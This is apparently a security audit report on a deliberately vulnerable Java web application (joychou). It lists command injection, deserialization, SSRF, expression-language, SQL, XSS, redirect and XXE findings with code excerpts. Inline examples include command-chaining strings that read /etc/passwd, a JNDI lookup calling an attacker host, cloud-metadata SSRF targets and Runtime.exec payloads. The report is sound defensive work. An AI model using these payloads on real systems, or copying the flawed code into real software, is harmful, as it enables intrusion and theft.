
## src/main/java/org/joychou/RMI/Server.java



### [HIGH] Insecure Java RMI Deserialization Exposure
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-502
- **Evidence**:
```
            Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
            LocateRegistry.createRegistry(1099);
            Registry registry = LocateRegistry.getRegistry();
            registry.bind("Hello", stub);
```
- **Explanation**: The application starts a Java RMI registry on the default port 1099 and exports a remote object without authentication, authorization, or deserialization filtering. Java RMI uses native Java serialization for remote method invocation and registry operations such as `bind`/`rebind`. A remote attacker can connect to port 1099 and send crafted serialized objects to the RMI transport or registry methods. If exploitable gadget classes are present on the classpath, this can trigger arbitrary object deserialization and lead to remote code execution or other severe compromise.

## src/main/java/org/joychou/controller/CommandInject.java



### [CRITICAL] OS Command Injection
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a shell command string executed by `sh -c`. An attacker can inject shell metacharacters such as `;`, `|`, `&&`, or newlines to execute arbitrary OS commands. For example, requesting `/codeinject?filepath=/tmp;cat%20/etc/passwd` causes the server to run `sh -c ls -la /tmp;cat /etc/passwd`, and the command output is returned to the attacker, resulting in remote code execution.

### [CRITICAL] OS Command Injection via Host Header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
        String host = request.getHeader("host");
        logger.info(host);
        String[] cmdList = new String[]{"sh", "-c", "curl " + host};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The `Host` header value is taken from the HTTP request and concatenated directly into a shell command executed by `sh -c`. Because the header is attacker-controlled and not sanitized, a crafted value such as `Host: hacked by joychou;cat /etc/passwd` causes the server to execute `sh -c curl hacked by joychou;cat /etc/passwd`. This allows arbitrary command execution on the server, with command output returned to the attacker.

## src/main/java/org/joychou/controller/Cors.java



### [HIGH] Reflected Origin with Credentials Enables CORS Data Theft
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```
        String origin = request.getHeader("origin");
        response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
        response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint reflects the attacker-controlled `Origin` request header directly into `Access-Control-Allow-Origin` while also setting `Access-Control-Allow-Credentials: true`. A malicious website can make a credentialed cross-origin request from a victim’s browser and read the response, exposing the returned personal information. If the endpoint is later changed to return authenticated or user-specific data, this enables cross-origin data theft and potentially account/session compromise.

### [LOW] Wildcard CORS Allows Any Origin to Read Endpoint Response
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```
        response.setHeader("Access-Control-Allow-Origin", "*");
        return info;
```
- **Explanation**: The endpoint sets `Access-Control-Allow-Origin: *`, allowing any website to read the response via a cross-origin request. Although credentials are not allowed here, the response contains hardcoded personal information, so an attacker can still fetch and read it from a malicious page. If the endpoint is later modified to return sensitive or user-specific data, this becomes a direct data exposure weakness.

## src/main/java/org/joychou/controller/Deserialize.java



### [CRITICAL] Unsafe Java deserialization of rememberMe cookie
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The endpoint takes an attacker-controlled `rememberMe` cookie, Base64-decodes it, and deserializes it using Java `ObjectInputStream` without any integrity check, signature verification, authentication, or strict class filtering. An attacker can submit a crafted serialized gadget chain, such as a Commons-Collections ysoserial payload, in the cookie and trigger arbitrary code execution with the privileges of the application.

### [CRITICAL] Jackson polymorphic deserialization via enableDefaultTyping
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
            mapper.writeValueAsString(obj);
        } catch (IOException e) {
            e.printStackTrace();
        }
```
- **Explanation**: The `payload` parameter is attacker-controlled and passed directly to `ObjectMapper.readValue(..., Object.class)` after `enableDefaultTyping()` is enabled. This enables unrestricted polymorphic deserialization, allowing an attacker to specify arbitrary Java types in the JSON payload. Dangerous classes or gadget chains can be instantiated and their setters/getters invoked, potentially leading to remote code execution, JNDI/LDAP injection, or other high-impact deserialization attacks.

## src/main/java/org/joychou/controller/Fastjson.java



### [CRITICAL] Insecure Deserialization via Fastjson autotype
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
        JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The endpoint passes attacker-controlled request body data directly to Fastjson `JSON.parseObject` without enabling SafeMode, explicitly disabling autoType, or restricting allowed classes. In vulnerable Fastjson versions/configurations, a JSON payload containing `@type` can cause arbitrary class instantiation and invocation of setters/getters. This can be exploited for remote code execution, JNDI injection, SSRF, or other gadget-chain attacks. The hardcoded `TemplatesImpl` payload in the same class demonstrates the known Fastjson autotype RCE pattern.

### [LOW] Information Disclosure via Raw Exception Messages
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```
            return e.toString();
```
- **Explanation**: The endpoint returns raw exception strings to the client. Malformed or malicious JSON can cause Fastjson to throw exceptions containing class names, parser configuration details, or internal error information. This can help an attacker determine whether autoType is enabled, which classes are reachable, or how deserialization fails, aiding exploitation of the deserialization endpoint.

## src/main/java/org/joychou/controller/FileUpload.java



## src/main/java/org/joychou/controller/Jwt.java



### [MEDIUM] Sensitive Cookie Without HttpOnly Flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT authentication token is stored in the `USER_COOKIE` cookie, but the cookie is not marked as `HttpOnly`. If an XSS vulnerability exists anywhere in the application, JavaScript can read `document.cookie`, steal the JWT, and use it to impersonate the victim for the lifetime of the token.

## src/main/java/org/joychou/controller/Log4j.java



### [CRITICAL] Log4j2 JNDI injection (Log4Shell)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-74
- **Evidence**:
```
        logger.error(token);
```
- **Explanation**: The attacker-controlled `token` request parameter is passed directly to `logger.error()`. If the application is running a vulnerable Log4j2 version, Log4j can interpret attacker-supplied lookup strings such as `${jndi:ldap://attacker-host/...}` and perform outbound JNDI lookups. This can allow remote code execution, arbitrary class loading, or data exfiltration depending on the enabled JNDI protocols and remote server behavior.

## src/main/java/org/joychou/controller/PathTraversal.java



### [HIGH] Path Traversal Leading to Arbitrary File Read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }

    private String getImgBase64(String imgFile) throws IOException {

        logger.info("Working directory: " + System.getProperty("user.dir"));
        logger.info("File path: " + imgFile);

        File f = new File(imgFile);
        if (f.exists() && !f.isDirectory()) {
            byte[] data = Files.readAllBytes(Paths.get(imgFile));
            return new String(Base64.encodeBase64(data));
        } else {
            return "File doesn't exist or is not a file.";
        }
    }
```
- **Explanation**: The `filepath` query parameter is passed directly to `File` and `Paths.get` without validation or confinement. An attacker can request paths such as `../../../../../etc/passwd` or application configuration files, causing the server to read arbitrary files accessible to the process and return their contents base64-encoded, resulting in sensitive information disclosure.

## src/main/java/org/joychou/controller/QLExpress.java



### [CRITICAL] Expression Language Injection Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-917
- **Evidence**:
```
        String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/qlexpress/vuln1` endpoint passes raw request body data directly to `ExpressRunner.execute()` as a QLExpress expression. QLExpress can instantiate Java classes and invoke methods, so an attacker can submit an expression that creates a `java.net.URLClassLoader`, loads a malicious class from an attacker-controlled URL, and executes it. This results in unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/Rce.java



### [CRITICAL] OS command injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The HTTP request parameter `cmd` is passed directly to `Runtime.exec`. An attacker can invoke `/rce/runtime/exec?cmd=/bin/sh -c id` or another command, causing arbitrary OS command execution in the context of the application and exposing command output.

### [CRITICAL] OS command injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
        String[] arrCmd = {"/bin/sh", "-c", cmd};
        ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
        Process p = processBuilder.start();
```
- **Explanation**: The user-supplied `cmd` parameter is passed to `/bin/sh -c`, which interprets shell metacharacters. An attacker can supply commands such as `id; cat /etc/passwd` or use command chaining to execute arbitrary OS commands and read the command output.

### [CRITICAL] Remote code execution via JavaScript engine load
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is inserted into a JavaScript `load()` call and evaluated by the script engine. An attacker can host a malicious JavaScript file that uses Java interop, such as `java.lang.Runtime.getRuntime().exec(...)`, to achieve remote code execution. The user-controlled URL can also be abused for server-side requests.

### [CRITICAL] Unsafe deserialization in SnakeYAML load
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
        Yaml y = new Yaml();
        y.load(content);
```
- **Explanation**: The `content` parameter is parsed by SnakeYAML using the default unsafe constructor, which can instantiate arbitrary Java objects from YAML tags. An attacker can supply a crafted YAML payload, such as one using `ScriptEngineManager` and `URLClassLoader`, to load remote code or trigger unsafe object construction, resulting in remote code execution.

### [CRITICAL] Code injection via GroovyShell evaluate
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
```
- **Explanation**: The `content` parameter is evaluated directly as Groovy code. An attacker can send payloads such as `"open -a Calculator".execute()` or use Java interop to execute arbitrary OS commands, read files, or perform other malicious actions in the application context.

## src/main/java/org/joychou/controller/SQLI.java



### [CRITICAL] SQL Injection via JDBC Statement string concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:64`
- **CWE**: CWE-89
- **Evidence**:
```
            // sqli vuln code
            Statement statement = con.createStatement();
            String sql = "select * from users where username = '" + username + "'";
            logger.info(sql);
            ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed with a `Statement`. An attacker can supply payloads such as `' OR '1'='1` to bypass the WHERE clause or use UNION-based SQL injection to retrieve arbitrary database contents, including user credentials.

### [CRITICAL] SQL Injection via PreparedStatement with concatenated SQL
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
            String sql = "select * from users where username = '" + username + "'";
            PreparedStatement st = con.prepareStatement(sql);

            logger.info(st.toString());
            ResultSet rs = st.executeQuery();
```
- **Explanation**: Although `PreparedStatement` is used, the SQL string is still built by concatenating untrusted input and no parameter placeholder is bound. This provides no protection against SQL injection. An attacker can use the same payloads as in the previous endpoint to modify the query semantics and exfiltrate data.

### [CRITICAL] SQL Injection via MyBatis username interpolation (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
/**
 * <p>Sql injection of mybatis vuln code.</p>
 * <a href="http://localhost:8080/sqli/mybatis/vuln01?username=joychou' or '1'='1">http://localhost:8080/sqli/mybatis/vuln01?username=joychou' or '1'='1</a>
 * <p>select * from users where username = 'joychou' or '1'='1' </p>
 */
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The controller passes raw user-controlled `username` directly to a MyBatis mapper method documented as vulnerable. The embedded query example shows the value being interpolated into the SQL text rather than bound as a parameter. An attacker can inject SQL syntax such as `' OR '1'='1` to return all rows or use UNION-based payloads to extract additional database data.

### [CRITICAL] SQL Injection via MyBatis username interpolation in LIKE query (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
/**
 * <p>Sql injection of mybatis vuln code.</p>
 * <a href="http://localhost:8080/sqli/mybatis/vuln02?username=joychou' or '1'='1">http://localhost:8080/sqli/mybatis/vuln02?username=joychou' or '1'='1</a>
 * <p>select * from users where username like '%joychou' or '1'='1%' </p>
 */
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The `username` parameter is passed to a MyBatis mapper method used in a LIKE query that interpolates the value directly into SQL. An attacker can break out of the quoted LIKE pattern and inject arbitrary SQL, for example to make the condition always true or to exfiltrate data through UNION-based injection.

### [CRITICAL] SQL Injection via MyBatis ORDER BY interpolation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
/**
 * <p>Sql injection of mybatis vuln code.</p>
 * <a href="http://localhost:8080/sqli/mybatis/orderby/vuln03?sort=id desc--">http://localhost:8080/sqli/mybatis/orderby/vuln03?sort=id desc--</a>
 * <p> select * from users order by id desc-- asc</p>
 */
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is passed directly into a MyBatis ORDER BY clause. The documented example shows attacker-controlled SQL syntax being inserted into the query. An attacker can use payloads such as `id desc--` to comment out the trailing clause or use boolean/time-based ORDER BY injection techniques to infer database contents.

### [HIGH] Sensitive Data Exposure: password values returned and logged
- **File**: `src/main/java/org/joychou/controller/SQLI.java:71`
- **CWE**: CWE-200
- **Evidence**:
```
            while (rs.next()) {
                String res_name = rs.getString("username");
                String res_pwd = rs.getString("password");
                String info = String.format("%s: %s\n", res_name, res_pwd);
                result.append(info);
                logger.info(info);
            }
```
- **Explanation**: The endpoint reads the `password` column from the database and returns it in the HTTP response, while also logging it. Even without SQL injection, an attacker can request known usernames and obtain password values or password hashes. When combined with SQL injection, this allows bulk credential theft.

## src/main/java/org/joychou/controller/SSRF.java



### [CRITICAL] Server-Side Request Forgery via unvalidated URL in URLConnectionVuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java`:46
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The endpoint passes the attacker-controlled `url` parameter directly to `HttpUtils.URLConnection()`. Because no protocol, host, IP, or redirect validation is performed, an attacker can make the server request internal services (e.g., `http://169.254.169.254/`, `http://localhost:8080/admin`) or local files (e.g., `file:///etc/passwd`). The fetched content is returned to the caller, leading to internal network scanning, cloud metadata theft, and arbitrary file disclosure.

### [CRITICAL] Server-Side Request Forgery via unvalidated URL in httpURLConnectionVuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java`:89
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The user-supplied `url` is passed directly to `HttpUtils.HttpURLConnection()` without validation. An attacker can force the application to issue requests to internal hosts, localhost services, or restricted network resources. Since the response body is returned to the user, this enables sensitive internal service interaction and data exfiltration.

### [CRITICAL] Arbitrary file disclosure and SSRF via unvalidated URL.openStream()
- **File**: `src/main/java/org/joychou/controller/SSRF.java`:130
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    InputStream inputStream = null;
    OutputStream outputStream = null;
    try {
        String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
        // download
        response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

        URL u = new URL(url);
        int length;
        byte[] bytes = new byte[1024];
        inputStream = u.openStream(); // send request
        outputStream = response.getOutputStream();
        while ((length = inputStream.read(bytes)) > 0) {
            outputStream.write(bytes, 0, length);
        }

    } catch (Exception e) {
        logger.error(e.toString());
    } finally {
        if (inputStream != null) {
            inputStream.close();
        }
        if (outputStream != null) {
            outputStream.close();
        }
    }
}
```
- **Explanation**: The endpoint constructs a `java.net.URL` directly from the attacker-controlled `url` and streams the response back to the client. Because no protocol or destination validation is performed, an attacker can use `file:///etc/passwd`, `file:///proc/self/environ`, or internal HTTP endpoints. The file content or internal response is written to the HTTP response, resulting in arbitrary local file read and SSRF-based internal service access.

### [CRITICAL] Server-Side Request Forgery via unvalidated URL in HttpSyncClients
- **File**: `src/main/java/org/joychou/controller/SSRF.java`:267
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The `url` parameter is forwarded directly to `HttpUtils.HttpAsyncClients()` with no validation. An attacker can cause the server to request internal network resources or cloud metadata endpoints. The response is returned to the attacker, enabling internal service probing and data theft.

### [CRITICAL] Server-Side Request Forgery via unvalidated URL in RestTemplateUrlBanRedirects
- **File**: `src/main/java/org/joychou/controller/SSRF.java`:281
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
```
- **Explanation**: The attacker-controlled `url` is passed to `httpService.RequestHttpBanRedirects()` without validation. Even if redirects are disabled, the application can still be forced to request internal HTTP services, localhost ports, or cloud metadata endpoints. The response is returned to the caller, allowing internal data access and service interaction.

### [CRITICAL] Server-Side Request Forgery via unvalidated URL in RestTemplateUrl
- **File**: `src/main/java/org/joychou/controller/SSRF.java`:289
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: The `url` parameter is directly supplied to `httpService.RequestHttp()` with no validation. This allows an attacker to make the application issue arbitrary HTTP requests to internal services. If the underlying client follows redirects, the attack surface is further increased. The fetched content is returned to the user, enabling SSRF-based data exfiltration and internal service abuse.

### [CRITICAL] Server-Side Request Forgery via unvalidated URL in hutoolHttp
- **File**: `src/main/java/org/joychou/controller/SSRF.java`:300
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint calls `HttpUtil.get(url)` directly with the attacker-controlled `url`. No validation is performed before the HTTP request is made. An attacker can target internal services, localhost endpoints, or cloud metadata APIs. The response body is returned to the caller, resulting in SSRF and sensitive information disclosure.

### [HIGH] Server-Side Request Forgery via DNS rebinding in DnsRebind
- **File**: `src/main/java/org/joychou/controller/SSRF.java`:310
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint performs a SSRF check on the URL string and then later makes a separate HTTP request to the same URL using `HttpUtil.get(url)`. If the validation resolves DNS separately from the final request, an attacker can use a DNS rebinding domain with a very short TTL: the first DNS lookup returns an allowed public IP, while the second lookup returns an internal IP. Setting the negative DNS TTL to `0` does not prevent positive DNS rebinding. This can bypass URL/IP validation and allow access to internal services or cloud metadata.

## src/main/java/org/joychou/controller/SSTI.java



### [CRITICAL] Server-Side Template Injection (Velocity)
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
Velocity.evaluate(context, swOut, "test", template);
```
- **Explanation**: The HTTP request parameter `template` is passed directly to `Velocity.evaluate`, allowing an attacker to supply malicious Velocity template syntax. Velocity templates can invoke Java reflection APIs, enabling arbitrary code execution on the server, such as running OS commands via `java.lang.Runtime`.

## src/main/java/org/joychou/controller/SpEL.java



### [CRITICAL] Spring Expression Language (SpEL) Injection
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The `value` request parameter is passed directly to `parseExpression(...)` and evaluated with the default SpEL evaluation context, which allows type references and method invocation. An attacker can submit a malicious expression such as `T(java.lang.Runtime).getRuntime().exec("...")` to execute arbitrary commands on the server, leading to remote code execution and full compromise of the application host.

### [CRITICAL] Spring Expression Language (SpEL) Injection via Template Expression
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917
- **Evidence**:
```
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: The `value` request parameter is parsed as a SpEL template expression using `TemplateParserContext` and evaluated against a `StandardEvaluationContext`, which permits access to Java types and methods. An attacker can supply an expression such as `#{T(java.lang.Runtime).getRuntime().exec("...")}` to execute arbitrary operating system commands, resulting in remote code execution.

## src/main/java/org/joychou/controller/URLRedirect.java



### [HIGH] Open Redirect via Spring MVC redirect prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The `url` request parameter is concatenated directly into Spring’s `redirect:` prefix and used as the redirect target without validation or whitelist enforcement. An attacker can craft a URL such as `http://trusted-site/urlRedirect/redirect?url=https://evil.example` to make the trusted application redirect users to an attacker-controlled site. This enables phishing, credential/token theft, and abuse of trusted-domain trust relationships.

### [HIGH] Open Redirect via Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
@RequestMapping("/setHeader")
    @ResponseBody
    public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
    }
```
- **Explanation**: The `url` parameter is read from the request and placed directly into the `Location` response header for a 301 redirect. Because the target URL is not validated, an attacker can cause the application to redirect users to arbitrary external sites. Since the redirect is a permanent 301, browsers and proxies may cache it, increasing the persistence and impact of the redirect abuse.

### [HIGH] Open Redirect via sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
@RequestMapping("/sendRedirect")
    @ResponseBody
    public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
    }
```
- **Explanation**: The `url` parameter is passed directly to `response.sendRedirect()` without any validation or whitelist check. An attacker can supply a malicious external URL and cause the trusted application to issue a redirect to that URL. This can be used for phishing campaigns, bypassing URL reputation checks, or stealing sensitive data if the redirect chain includes authentication tokens or session identifiers.

## src/main/java/org/joychou/controller/XSS.java



### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:30`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The endpoint returns the user-supplied `xss` parameter directly in the HTTP response body without HTML encoding or context-aware output escaping. If the response is interpreted as HTML, an attacker can supply a payload such as `<script>alert(1)</script>` and execute JavaScript in the victim’s browser, enabling session theft, phishing, or actions performed as the victim.

### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
- **Explanation**: The `xss` parameter is stored unsanitized in a cookie. Later, `/xss/stored/show` reads the cookie and returns it directly without encoding:

```
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```

An attacker can store a JavaScript payload in the victim’s cookie and have it executed when the victim accesses the show endpoint, resulting in persistent XSS against the affected user.

## src/main/java/org/joychou/controller/XStreamRce.java



### [CRITICAL] Unsafe XStream Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:29`
- **CWE**: CWE-502
- **Evidence**:
```
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-supplied XML directly with XStream while explicitly allowing any type via `AnyTypePermission.ANY`. This disables XStream's type safety controls and permits instantiation of arbitrary Java objects from the request body. An attacker can send a crafted XML payload to `/xstream` to trigger known XStream gadget chains, resulting in remote code execution on the server.

## src/main/java/org/joychou/controller/XXE.java



### [HIGH] XML External Entity Injection via XMLReaderFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```
            XMLReader xmlReader = XMLReaderFactory.createXMLReader();
            xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The endpoint accepts attacker-controlled XML from the HTTP request body and parses it with a default `XMLReader` that has not disabled DTDs or external entity resolution. A crafted XML document can reference external general or parameter entities to read local files, trigger SSRF requests to internal services, or cause denial of service.

### [HIGH] XML External Entity Injection via JDOM2 SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
            SAXBuilder builder = new SAXBuilder();
            // org.jdom2.Document document
            builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The `SAXBuilder` is used with its default configuration to parse request-body XML. Because external entity resolution is not disabled, an attacker can submit XML containing external entities to perform file disclosure, SSRF, or denial-of-service attacks.

### [HIGH] XML External Entity Injection via dom4j SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
            SAXReader reader = new SAXReader();
            // org.dom4j.Document document
            reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The endpoint parses attacker-supplied XML using a default `SAXReader` without disabling DTDs or external entities. This allows an attacker to use external entity references to read files or make internal network requests.

### [HIGH] XML External Entity Injection via SAXParserFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
            SAXParserFactory spf = SAXParserFactory.newInstance();
            SAXParser parser = spf.newSAXParser();
            parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The XML is parsed with a default `SAXParser` that has not been configured to disallow DTDs or external entities. An attacker can exploit this by supplying XML with external entity definitions to read local resources or trigger SSRF.

### [HIGH] XML External Entity Injection via Apache Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
            Digester digester = new Digester();
            digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The request body is parsed by `Digester` without disabling external entity resolution. An attacker can submit XML containing external entities to cause file disclosure, SSRF, or denial-of-service conditions.

### [CRITICAL] Reflected XML External Entity Injection via DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
            DocumentBuilder db = dbf.newDocumentBuilder();
            InputSource is = new InputSource(request.getInputStream());
            Document document = db.parse(is);  // parse xml

            // 遍历xml节点name和value
            StringBuilder buf = new StringBuilder();
            NodeList rootNodeList = document.getChildNodes();
            for (int i = 0; i < rootNodeList.getLength(); i++) {
                Node rootNode = rootNodeList.item(i);
                NodeList child = rootNode.getChildNodes();
